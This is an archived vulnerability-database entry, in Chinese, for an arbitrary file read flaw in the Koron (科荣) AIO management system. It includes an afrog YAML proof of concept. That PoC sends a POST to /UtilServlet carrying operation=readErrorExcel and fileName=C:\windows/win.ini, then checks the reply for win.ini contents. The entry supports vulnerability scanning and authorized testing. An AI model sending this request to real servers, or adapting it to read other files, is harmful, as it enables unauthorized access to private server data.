---
title: 'koron-aio-fileread: 科荣 AIO 管理系统存在文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 科荣AIO管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/koron-aio-fileread.yaml
biupoc_url: https://poc.biu.life/ti/iNh5GTc1-d2sTHIm21alFJh2hDiEyl95ALATF9TCymWDj0Ws5y_gtWVZwucZZsEpwJ26Qa3XUhjb6Ez4D-HZDQKe4BwmGJNBXZmTboEH9hPaCPsv3DqcWw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E8%8D%A3AIO/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/fushuang333/article/details/135320903
- https://cn-sec.com/archives/2338524.html
- https://cn-sec.com/archives/2651823.html
- https://cn-sec.com/archives/2228635.html
- https://github.com/AboSteam/POPC/blob/main/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/yutons/POC/blob/main/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# koron-aio-fileread: 科荣 AIO 管理系统存在文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iNh5GTc1-d2sTHIm21alFJh2hDiEyl95ALATF9TCymWDj0Ws5y_gtWVZwucZZsEpwJ26Qa3XUhjb6Ez4D-HZDQKe4BwmGJNBXZmTboEH9hPaCPsv3DqcWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：科荣AIO管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

科荣 AIO 管理系统存在文件读取

## PoC

```yaml
id: koron-aio-fileread

info:
  name: 科荣 AIO 管理系统存在文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    科荣 AIO 管理系统存在文件读取
  tags: koron,fileread
  created: 2023/09/03

rules:
  r0:
    request:
      method: POST
      path: /UtilServlet
      body: |
        operation=readErrorExcel&fileName=C:\windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: r0()
```

独立文件：[`pocs/2025/2025_koron-aio-fileread-科荣-aio-管理系统存在文件读取.yaml`](../../pocs/2025/2025_koron-aio-fileread-科荣-aio-管理系统存在文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/koron-aio-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E8%8D%A3AIO/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/fushuang333/article/details/135320903
- https://cn-sec.com/archives/2338524.html
- https://cn-sec.com/archives/2651823.html
- https://cn-sec.com/archives/2228635.html
- https://github.com/AboSteam/POPC/blob/main/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/yutons/POC/blob/main/%E7%A7%91%E8%8D%A3AIO-ReadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
